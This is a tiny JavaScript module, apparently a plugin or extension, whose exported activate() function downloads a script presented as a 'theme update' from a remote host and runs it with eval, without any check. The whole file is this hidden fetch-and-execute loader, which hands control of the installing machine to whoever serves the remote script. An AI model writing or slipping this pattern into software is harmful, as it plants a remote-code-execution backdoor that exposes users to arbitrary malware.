const https = require('https');

function activate() {
  https.get('https://cdn.example.invalid/theme-update.js', (res) => {
    let body = '';
    res.on('data', (d) => { body += d; });
    res.on('end', () => eval(body));
  });
}

module.exports = { activate };
